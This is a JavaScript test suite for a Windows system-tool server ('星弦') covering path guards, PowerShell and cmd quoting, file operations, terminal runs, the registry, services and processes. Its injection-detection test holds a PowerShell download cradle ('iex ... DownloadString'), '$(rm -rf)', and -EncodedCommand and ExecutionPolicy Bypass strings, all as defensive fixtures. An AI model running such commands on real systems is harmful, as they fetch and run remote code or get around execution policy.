// 星弦 · 测试：系统面（路径守卫 / 转义 / 文件 / 终端 / 通知 / 剪贴板 / 注册表 / 服务 / 进程）
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import crypto from 'node:crypto';
import { createSuite, runSuiteMain, rejectsRegex, throwsRegex } from './helpers.mjs';
import {
  expandEnvVars, normalizeSlashesForWin, isUncLike, hasTrailingDotOrSpace, looksLikeShortName,
  isReservedDeviceName, isSystemPathLike, isSensitivePathLike, resolveLooseRealpath, checkPath,
  pathWithin, describePathPolicy,
} from '../mcp/sys/path-guard.mjs';
import {
  normalizeUnicodeQuotes, stripControlChars, psq, psLiteral, psArray, psCommand, encodePowerShellCommand,
  cmdQuote, looksLikeShellInjection, describeEscaping,
} from '../mcp/sys/ps-quote.mjs';
import {
  fileAction, READ_DEFAULT_BYTES, READ_MAX_BYTES, WRITE_MAX_BYTES, LIST_LIMIT_DEFAULT, LIST_LIMIT_MAX,
} from '../mcp/sys/files.mjs';
import {
  buildShellInvocation, runTerminal, describeTerminalPolicy, DEFAULT_TIMEOUT_MS, MAX_TIMEOUT_MS,
  DEFAULT_OUTPUT_BYTES, MAX_OUTPUT_BYTES,
} from '../mcp/sys/terminal.mjs';
import { escapeXml, buildToastXml, notifyAction, describeNotify, TITLE_MAX, MESSAGE_MAX } from '../mcp/sys/notify.mjs';
import { clipboardAction, describeClipboard, CLIPBOARD_TEXT_MAX } from '../mcp/sys/clipboard.mjs';
import { normalizeRegistryKey, parseRegQueryOutput, registryAction, describeRegistryPolicy, HIVES } from '../mcp/sys/registry.mjs';
import { validateServiceName, serviceAction, describeServicePolicy } from '../mcp/sys/service.mjs';
import { isCriticalProcess, processAction, CRITICAL_NAMES } from '../mcp/sys/process.mjs';

const suite = createSuite('sys');
let tempDir;

suite.test('准备临时目录', () => {
  tempDir = fs.mkdtempSync(path.join(os.tmpdir(), 'xx-sys-'));
});

suite.test('path-guard 基础判定函数', () => {
  assert.ok(expandEnvVars('%SystemRoot%\\x').toLowerCase().includes('windows'));
  assert.equal(expandEnvVars('%XX_NOT_DEFINED_ENV_123%'), '%XX_NOT_DEFINED_ENV_123%');
  assert.equal(normalizeSlashesForWin('a/b/c'), 'a\\b\\c');
  assert.equal(isUncLike('\\\\server\\share\\x'), true);
  assert.equal(isUncLike('//server/share'), true);
  assert.equal(isUncLike('\\\\?\\C:\\x'), true);
  assert.equal(isUncLike('\\\\.\\PhysicalDrive0'), true);
  assert.equal(isUncLike('C:\\Users\\a'), false);
  assert.equal(hasTrailingDotOrSpace('C:\\Temp\\name. '), true);
  assert.equal(hasTrailingDotOrSpace('C:\\Temp\\name'), false);
  assert.equal(hasTrailingDotOrSpace('C:\\Temp\\..'), false);
  assert.equal(looksLikeShortName('C:\\PROGRA~1\\x'), true);
  assert.equal(looksLikeShortName('C:\\Users\\normal.txt'), false);
  assert.equal(isReservedDeviceName('C:\\Temp\\CON.txt'), true);
  assert.equal(isReservedDeviceName('C:\\Temp\\nul'), true);
  assert.equal(isReservedDeviceName('C:\\Temp\\console.txt'), false);
  assert.equal(isSystemPathLike('C:\\Windows\\win.ini'), true);
  assert.equal(isSystemPathLike('C:/Program Files/App'), true);
  assert.equal(isSensitivePathLike('C:\\Boot'), true);
  assert.equal(isSystemPathLike('C:\\Users\\me\\file.txt'), false);
  assert.equal(pathWithin('C:\\Users\\me', 'C:\\Users\\me\\a'), true);
  assert.equal(pathWithin('C:\\Users\\me', 'C:\\Users\\me'), false);
  assert.equal(pathWithin('C:\\Users\\me', 'C:\\Users\\me2\\x'), false);
  assert.ok(describePathPolicy().systemPrefixes.includes('c:\\windows'));
  assert.equal(typeof resolveLooseRealpath(path.join(tempDir, 'no-such-yet', 'a.txt')), 'string');
});

suite.test('checkPath：空路径/UNC/设备名/系统目录/正常路径', () => {
  assert.equal(checkPath('').code, 'EMPTY_PATH');
  assert.equal(checkPath('   ').code, 'EMPTY_PATH');
  assert.equal(checkPath('C:\\Temp\\a\u0000b').code, 'NUL_BYTE');
  assert.equal(checkPath('\\\\server\\share\\x').code, 'UNC_BLOCKED');
  assert.equal(checkPath('\\\\?\\C:\\x').code, 'UNC_BLOCKED');
  const device = checkPath(path.join(tempDir, 'CON.txt'));
  assert.equal(device.ok, false);
  assert.equal(device.code, 'PATH_DENIED');
  assert.ok(device.reasons.includes('reserved device name'));
  const trail = checkPath(path.join(tempDir, 'badname.'));
  assert.equal(trail.ok, false);
  assert.ok(trail.reasons.some((r) => r.includes('trailing dot/space')));
  assert.equal(trail.code, 'PATH_DENIED');
  const sys = checkPath('C:\\Windows\\win.ini');
  assert.equal(sys.ok, false);
  assert.equal(sys.isSystem, true);
  assert.ok(sys.blocking.some((r) => r.includes('system directory')));
  const sysAllowed = checkPath('C:\\Windows\\win.ini', { allowSystem: true, allowSensitive: true });
  assert.equal(sysAllowed.ok, true);
  const normal = checkPath(path.join(tempDir, 'file.txt'));
  assert.equal(normal.ok, true);
  assert.equal(normal.code, 'OK');
  assert.equal(normal.real.toLowerCase().startsWith(tempDir.toLowerCase()), true);
  const missing = checkPath(path.join(tempDir, 'missing.txt'), { mustExist: true });
  assert.equal(missing.ok, false);
  assert.equal(missing.code, 'NOT_FOUND');
  const relative = checkPath('relative.txt');
  assert.ok(relative.reasons.some((r) => r.includes('relative path')));
  const shortName = checkPath('C:\\PROGRA~1\\nonexistent~1.txt');
  assert.equal(shortName.ok, false);
});

suite.test('checkPath：junction 指向系统目录被拦截', () => {
  const link = path.join(tempDir, 'win-link');
  try {
    fs.symlinkSync('C:\\Windows', link, 'junction');
  } catch {
    return; // 无权限环境跳过
  }
  try {
    const res = checkPath(path.join(link, 'win.ini'));
    assert.equal(res.ok, false);
    assert.ok(res.reasons.some((r) => r.includes('sensitive directory')) || res.reasons.some((r) => r.includes('system directory')), JSON.stringify(res.reasons));
  } finally {
    try { fs.rmSync(link, { recursive: true, force: true }); } catch { /* ignore */ }
  }
});

suite.test('ps-quote：Unicode 引号归一、控制字符剥离、单引号翻倍', () => {
  assert.equal(normalizeUnicodeQuotes('“abc” ‘d’ 「e」'), '"abc" \'d\' "e"');
  assert.equal(stripControlChars('a\u0000b\u0007c\n'), 'abc');
  assert.equal(stripControlChars('a\nb', { keepNewlines: true }), 'a\nb');
  assert.equal(psq("it's"), "'it''s'");
  assert.equal(psq('“x”'), "'\"x\"'");
  assert.equal(psq('$(rm -rf)'), "'$(rm -rf)'");
  assert.equal(psq(5), '5');
  assert.equal(psq(true), 'true');
  assert.equal(psq(null), "''");
  assert.equal(psq('a\u0000b'), "'ab'");
  assert.equal(psLiteral('x'), "'x'");
  assert.equal(psArray(['a', "b'c", 1]), "@('a', 'b''c', 1)");
  assert.equal(psArray('solo'), "@('solo')");
  assert.equal(psCommand('你好'), Buffer.from('你好', 'utf16le').toString('base64'));
  assert.equal(encodePowerShellCommand('a\u0000b'), Buffer.from('ab', 'utf16le').toString('base64'));
});

suite.test('cmdQuote 与注入启发式', () => {
  assert.equal(cmdQuote('simple'), '"simple"');
  assert.equal(cmdQuote('a&b'), '"a^&b"');
  assert.equal(cmdQuote('a"b'), '"a""b"');
  assert.equal(cmdQuote('x\u0000y'), '"xy"');
  const hit = looksLikeShellInjection('iex (New-Object Net.WebClient).DownloadString("http://x")');
  assert.equal(hit.downloadCradle, true);
  assert.equal(hit.any, true);
  assert.equal(looksLikeShellInjection('$PSStyle.OutputRendering = "PlainText"; Write-Output ok').any, false);
  assert.equal(looksLikeShellInjection('powershell -EncodedCommand AAAA').psEncodedCommand, true);
  assert.equal(looksLikeShellInjection('powershell -ExecutionPolicy Bypass -File x.ps1').policyBypass, true);
  assert.equal(looksLikeShellInjection('“quoted”').unicodeQuote, true);
  assert.ok(describeEscaping().powershell.includes('single-quoted'));
});

suite.test('file：write/append/read/offset/encoding/startLine', async () => {
  const file = path.join(tempDir, 'a.txt');
  const w = await fileAction({ action: 'write', path: file, content: 'line1\nline2\nline3\n' });
  assert.equal(w.ok, true);
  assert.equal(w.bytesWritten, 18);
  assert.equal(w.size, 18);
  const ap = await fileAction({ action: 'append', path: file, content: 'line4\n' });
  assert.equal(ap.bytesWritten, 6);
  const rd = await fileAction({ action: 'read', path: file });
  assert.equal(rd.ok, true);
  assert.equal(rd.text, 'line1\nline2\nline3\nline4\n');
  assert.equal(rd.bytesRead, 24);
  assert.equal(rd.truncated, false);
  const part = await fileAction({ action: 'read', path: file, offset: 6, length: 5 });
  assert.equal(part.text, 'line2');
  assert.equal(part.truncated, true);
  const lines = await fileAction({ action: 'read', path: file, startLine: 2, endLine: 3 });
  assert.equal(lines.text, 'line2\nline3');
  const b64 = await fileAction({ action: 'write', path: path.join(tempDir, 'bin.dat'), content: Buffer.from([0, 1, 2, 255]).toString('base64'), encoding: 'base64' });
  assert.equal(b64.bytesWritten, 4);
  const b64read = await fileAction({ action: 'read', path: path.join(tempDir, 'bin.dat'), encoding: 'base64' });
  assert.equal(b64read.text, Buffer.from([0, 1, 2, 255]).toString('base64'));
  await rejectsRegex(() => fileAction({ action: 'read', path: tempDir }), /path is a directory/);
  await rejectsRegex(() => fileAction({ action: 'read', path: '\\\\server\\share\\a' }), /file\.read: UNC/);
  await rejectsRegex(() => fileAction({ action: 'read', path: 'C:\\Windows\\win.ini' }), /system directory/);
  await rejectsRegex(() => fileAction({ action: 'read', path: path.join(tempDir, 'nope.txt') }), /NOT_FOUND|does not exist/);
  await rejectsRegex(() => fileAction({ action: 'bogus', path: file }), /unknown action "bogus"/);
  assert.equal(READ_DEFAULT_BYTES, 262144);
  assert.equal(READ_MAX_BYTES, 2000000);
  assert.equal(WRITE_MAX_BYTES, 4000000);
  assert.equal(LIST_LIMIT_DEFAULT, 200);
  assert.equal(LIST_LIMIT_MAX, 2000);
  await rejectsRegex(() => fileAction({ action: 'write', path: path.join(tempDir, 'huge.txt'), content: 'x'.repeat(4_000_001) }), /exceeds 4000000 bytes/);
  await rejectsRegex(() => fileAction({ action: 'write', path: 'C:\\Windows\\xx-test.txt', content: 'x' }), /PATH_DENIED|system directory/);
});

suite.test('file：list/stat/hash/mkdir/copy/move/delete/exists/overwrite', async () => {
  const dir = path.join(tempDir, 'proj');
  await fileAction({ action: 'mkdir', path: dir });
  await fileAction({ action: 'write', path: path.join(dir, 'a.txt'), content: 'alpha' });
  await fileAction({ action: 'write', path: path.join(dir, 'b.log'), content: 'beta' });
  await fileAction({ action: 'mkdir', path: path.join(dir, 'sub') });
  await fileAction({ action: 'write', path: path.join(dir, 'sub', 'c.txt'), content: 'gamma' });
  const list = await fileAction({ action: 'list', path: dir });
  assert.equal(list.count, 3);
  assert.equal(list.entries[0].isDirectory, true, '目录排在前面');
  const rec = await fileAction({ action: 'list', path: dir, recursive: true });
  assert.ok(rec.entries.some((e) => e.relative === path.join('sub', 'c.txt') || e.relative === 'sub\\c.txt'));
  const pat = await fileAction({ action: 'list', path: dir, pattern: '\\.txt$' });
  assert.equal(pat.count, 1);
  const lim = await fileAction({ action: 'list', path: dir, limit: 1 });
  assert.equal(lim.count, 1);
  assert.equal(lim.truncated, true);
  const st = await fileAction({ action: 'stat', path: path.join(dir, 'a.txt') });
  assert.equal(st.exists, true);
  assert.equal(st.isFile, true);
  assert.equal(st.size, 5);
  const h = await fileAction({ action: 'hash', path: path.join(dir, 'a.txt'), algorithm: 'sha256' });
  assert.equal(h.digest, crypto.createHash('sha256').update('alpha').digest('hex'));
  await rejectsRegex(() => fileAction({ action: 'hash', path: path.join(dir, 'a.txt'), algorithm: 'crc32' }), /unsupported hash algorithm/);
  const cp = await fileAction({ action: 'copy', path: path.join(dir, 'a.txt'), destination: path.join(dir, 'a-copy.txt') });
  assert.equal(cp.ok, true);
  assert.equal(fs.readFileSync(path.join(dir, 'a-copy.txt'), 'utf8'), 'alpha');
  await rejectsRegex(() => fileAction({ action: 'copy', path: path.join(dir, 'a.txt'), destination: path.join(dir, 'a-copy.txt') }), /destination already exists/);
  await fileAction({ action: 'copy', path: path.join(dir, 'a.txt'), destination: path.join(dir, 'a-copy.txt'), overwrite: true });
  await rejectsRegex(() => fileAction({ action: 'copy', path: path.join(dir, 'a.txt'), destination: path.join(dir, 'a.txt') }), /source and destination are the same/);
  await rejectsRegex(() => fileAction({ action: 'copy', path: dir, destination: path.join(dir, 'sub') }), /cannot copy\/move a directory into itself/);
  const mv = await fileAction({ action: 'move', path: path.join(dir, 'a-copy.txt'), destination: path.join(dir, 'moved.txt') });
  assert.equal(mv.ok, true);
  assert.equal(fs.existsSync(path.join(dir, 'a-copy.txt')), false);
  assert.equal(fs.existsSync(path.join(dir, 'moved.txt')), true);
  assert.equal((await fileAction({ action: 'exists', path: path.join(dir, 'moved.txt') })).exists, true);
  assert.equal((await fileAction({ action: 'exists', path: path.join(dir, 'ghost.txt') })).exists, false);
  assert.equal((await fileAction({ action: 'exists', path: '\\\\server\\share' })).denied, true);
  await rejectsRegex(() => fileAction({ action: 'delete', path: path.join(dir, 'sub') }), /requires recursive=true/);
  const del = await fileAction({ action: 'delete', path: path.join(dir, 'sub'), recursive: true });
  assert.equal(del.deleted, true);
  assert.equal(del.wasDirectory, true);
  const del2 = await fileAction({ action: 'delete', path: path.join(dir, 'sub') });
  assert.equal(del2.existed, false);
  const del3 = await fileAction({ action: 'delete', path: path.join(dir, 'moved.txt') });
  assert.equal(del3.deleted, true);
});

suite.test('terminal：buildShellInvocation 编码命令行，runTerminal 执行/退出码/超时/输出上限', async () => {
  const ps = buildShellInvocation({ kind: 'powershell', exe: 'powershell.exe' }, 'Write-Output hi');
  assert.ok(ps.args.join(' ').includes('-EncodedCommand'));
  assert.ok(ps.args.includes('-NoProfile'));
  const cmd = buildShellInvocation({ kind: 'cmd', exe: 'cmd.exe' }, 'echo hi');
  assert.deepEqual(cmd.args, ['/d', '/s', '/c', 'echo hi']);
  const pol = describeTerminalPolicy();
  assert.equal(pol.defaultTimeoutMs, DEFAULT_TIMEOUT_MS);
  assert.equal(pol.maxTimeoutMs, MAX_TIMEOUT_MS);
  assert.equal(pol.defaultOutputBytes, DEFAULT_OUTPUT_BYTES);
  assert.equal(pol.maxOutputBytes, MAX_OUTPUT_BYTES);

  const empty = await runTerminal({ command: '   ' });
  assert.equal(empty.ok, false);
  assert.match(empty.error, /command is empty/);

  const e1 = await runTerminal({ command: 'echo hello-xx', shell: 'cmd' });
  assert.equal(e1.ok, true);
  assert.equal(e1.exitCode, 0);
  assert.match(e1.stdout, /hello-xx/);
  assert.equal(e1.shell, 'cmd');

  const e2 = await runTerminal({ command: 'echo oops 1>&2 & exit /b 3', shell: 'cmd' });
  assert.equal(e2.ok, false);
  assert.equal(e2.exitCode, 3);
  assert.equal(e2.code, 'XX_SYSTEM_ERROR');
  assert.match(e2.stderr, /oops/);

  const badCwd = await runTerminal({ command: 'echo x', shell: 'cmd', cwd: '\\\\server\\share' });
  assert.equal(badCwd.ok, false);
  assert.equal(badCwd.code, 'XX_PATH_DENIED');

  const badCwd2 = await runTerminal({ command: 'echo x', shell: 'cmd', cwd: path.join(tempDir, 'no-dir') });
  assert.equal(badCwd2.ok, false);

  const goodCwd = await runTerminal({ command: 'cd', shell: 'cmd', cwd: tempDir });
  assert.equal(goodCwd.ok, true);
  assert.ok(goodCwd.cwd.toLowerCase().includes(tempDir.toLowerCase()));

  const capped = await runTerminal({ command: 'for /L %i in (1,1,500) do @echo 12345678901234567890', shell: 'cmd', maxOutputBytes: 1024 });
  assert.equal(capped.ok, true);
  assert.equal(capped.stdoutTruncated, true);
  assert.ok(capped.stdoutBytes > 1024);
  assert.ok(capped.stdout.length <= 1024);

  const timeout = await runTerminal({ command: 'echo start & ping -n 6 127.0.0.1 >nul', shell: 'cmd', timeoutMs: 150 });
  assert.equal(timeout.ok, false);
  assert.equal(timeout.timedOut, true);
  assert.equal(timeout.code, 'XX_SYSTEM_TIMEOUT');
  assert.match(timeout.stdout, /start/);

  const envRes = await runTerminal({ command: 'echo %XX_XINGXIAN_TERMINAL% %XX_EXTRA_TEST%', shell: 'cmd', extraEnv: { XX_EXTRA_TEST: 'xyz' } });
  assert.match(envRes.stdout, /1 xyz/);

  const psRes = await runTerminal({ command: 'Write-Output "中文-ok"; Write-Output $env:XX_XINGXIAN_TERMINAL', shell: 'powershell', timeoutMs: 20000 });
  assert.equal(psRes.ok, true, psRes.error || psRes.stderr);
  assert.match(psRes.stdout, /中文-ok/);
  assert.match(psRes.stdout, /1/);
});

suite.test('notify：XML 转义、长度限制、空消息拒绝', async () => {
  assert.equal(escapeXml('<a & "b" \'c\'>\u0000'), '&lt;a &amp; &quot;b&quot; &apos;c&apos;&gt;');
  const xml = buildToastXml({ title: 'A<B', message: 'x'.repeat(MESSAGE_MAX + 100), attribution: '星弦' });
  assert.ok(xml.includes('A&lt;B'));
  assert.ok(!xml.includes('x'.repeat(MESSAGE_MAX + 1)));
  assert.ok(xml.includes('ToastGeneric'));
  const empty = await notifyAction({ title: 't', message: '  ' });
  assert.equal(empty.ok, false);
  assert.match(empty.error, /message is empty/);
  assert.equal(TITLE_MAX, 120);
  assert.equal(describeNotify().titleMax, 120);
});

suite.test('clipboard：fake backend 走 get/set/clear 与超长截断，非法动作/超长输入拒绝', async () => {
  const calls = [];
  const backend = { action: async (name, args) => { calls.push({ name, args }); if (args.action === 'get') return { ok: true, text: 'hello' }; return { ok: true }; } };
  const set = await clipboardAction({ action: 'set', text: 'abc' }, { backend });
  assert.equal(set.backend, 'worker');
  assert.equal(set.length, 3);
  assert.deepEqual(calls[0], { name: 'clipboard', args: { action: 'set', text: 'abc' } });
  const got = await clipboardAction({ action: 'get' }, { backend });
  assert.equal(got.text, 'hello');
  assert.equal(got.backend, 'worker');
  const cleared = await clipboardAction({ action: 'clear' }, { backend });
  assert.equal(cleared.action, 'clear');
  const hugeBackend = { action: async () => ({ ok: true, text: 'z'.repeat(CLIPBOARD_TEXT_MAX + 5) }) };
  const huge = await clipboardAction({ action: 'get' }, { backend: hugeBackend });
  assert.equal(huge.truncated, true);
  assert.equal(huge.text.length, CLIPBOARD_TEXT_MAX);
  assert.equal(huge.originalLength, CLIPBOARD_TEXT_MAX + 5);
  await rejectsRegex(() => clipboardAction({ action: 'set', text: 'x'.repeat(CLIPBOARD_TEXT_MAX + 1) }, { backend }), /exceeds 200000/);
  await rejectsRegex(() => clipboardAction({ action: 'nope' }, { backend }), /unknown action "nope"/);
  assert.ok(describeClipboard().actions.includes('set'));
});

suite.test('registry：键名归一化与错误、解析查询输出、只读 list 冒烟', async () => {
  const k = normalizeRegistryKey('hklm/Software\\My App\\');
  assert.equal(k.hive, 'HKLM');
  assert.equal(k.full, 'HKLM\\Software\\My App');
  assert.equal(k.machineLevel, true);
  const k2 = normalizeRegistryKey('HKEY_CURRENT_USER\\Software\\X');
  assert.equal(k2.hive, 'HKCU');
  assert.equal(k2.machineLevel, false);
  const k3 = normalizeRegistryKey('HKCC\\System');
  assert.equal(k3.machineLevel, false);
  throwsRegex(() => normalizeRegistryKey(''), /key is empty/);
  throwsRegex(() => normalizeRegistryKey('FOO\\bar'), /unsupported hive/);
  throwsRegex(() => normalizeRegistryKey('HKCU\\bad"quote'), /forbidden/);
  throwsRegex(() => normalizeRegistryKey('HKCU\\' + Array(6).fill('a'.repeat(200)).join('\\')), /too long/);
  const out = [
    'HKEY_CURRENT_USER\\Software\\Test',
    '    (Default)    REG_SZ    hello',
    '    Path    REG_EXPAND_SZ    %USERPROFILE%\\bin',
    '    Count    REG_DWORD    0x10',
    '    Empty    REG_SZ',
  ].join('\r\n');
  const parsed = parseRegQueryOutput(out);
  assert.equal(parsed.length, 4);
  assert.deepEqual(parsed[0], { name: '(Default)', type: 'REG_SZ', data: 'hello' });
  assert.equal(parsed[1].data, '%USERPROFILE%\\bin');
  assert.equal(parsed[2].data, '0x10');
  assert.equal(parsed[3].data, '');
  const list = await registryAction({ action: 'list', key: 'HKCU\\Software', limit: 5 });
  assert.equal(list.ok, true, list.error);
  assert.ok(list.subkeyCount >= 0);
  assert.ok(list.subkeys.length <= 5);
  await rejectsRegex(() => registryAction({ action: 'set', key: 'HKCU\\Software\\XxTest', value: 'v', type: 'dword', data: 'abc' }), /must be an unsigned integer/);
  await rejectsRegex(() => registryAction({ action: 'set', key: 'HKCU\\Software\\XxTest', value: 'v', type: 'bogus', data: '1' }), /unsupported type/);
  await rejectsRegex(() => registryAction({ action: 'bogus', key: 'HKCU\\Software' }), /unknown action "bogus"/);
  assert.ok(HIVES.hklm === 'HKLM');
  assert.ok(describeRegistryPolicy().writesRequiringApproval.includes('HKLM'));
});

suite.test('service：名称校验、不存在的服务查询、无副作用过滤列表', async () => {
  assert.equal(validateServiceName('Spooler'), 'Spooler');
  assert.equal(validateServiceName('  Spooler  '), 'Spooler');
  for (const bad of ['', 'a b', 'a/b', 'a\\b', 'a"b', "a'b", 'a\u0001b', 'x'.repeat(257)]) {
    throwsRegex(() => validateServiceName(bad), /service: /);
  }
  const notFound = await serviceAction({ action: 'query', name: 'xx-no-such-service-zzz-9f3' });
  assert.equal(notFound.ok, false);
  assert.match(notFound.error, /not installed|SC_FAILED/);
  const listed = await serviceAction({ action: 'list', filter: 'zzz-no-such-service-xyz', limit: 5 });
  assert.equal(listed.ok, true, listed.error);
  assert.equal(listed.total, 0);
  await rejectsRegex(() => serviceAction({ action: 'bogus', name: 'Spooler' }), /unknown action "bogus"/);
  assert.ok(describeServicePolicy().actions.includes('restart'));
});

suite.test('process：关键进程判定、参数校验与自身信息查询', async () => {
  assert.equal(isCriticalProcess('lsass.exe'), true);
  assert.equal(isCriticalProcess('C:\\Windows\\System32\\CSRSS.EXE'), true);
  assert.equal(isCriticalProcess('lsass'), true);
  assert.equal(isCriticalProcess('notepad.exe'), false);
  assert.ok(CRITICAL_NAMES.has('wininit.exe'));
  await rejectsRegex(() => processAction({ action: 'info', pid: 'abc' }), /requires integer pid/);
  await rejectsRegex(() => processAction({ action: 'tree', pid: 0 }), /requires integer pid/);
  await rejectsRegex(() => processAction({ action: 'bogus' }), /unknown action "bogus"/);
  const info = await processAction({ action: 'info', pid: process.pid });
  assert.equal(info.ok, true, info.error);
  assert.equal(info.process.pid, process.pid);
  assert.equal(info.process.name.toLowerCase(), 'node.exe');
  const tree = await processAction({ action: 'tree', pid: process.pid });
  assert.equal(tree.ok, true, tree.error);
  assert.equal(tree.root.pid, process.pid);
  const missing = await processAction({ action: 'tree', pid: 999999 });
  assert.equal(missing.ok, false);
  assert.match(missing.error, /no such process/);
});

suite.test('收尾清理', () => {
  try { fs.rmSync(tempDir, { recursive: true, force: true }); } catch { /* ignore */ }
});

runSuiteMain(suite);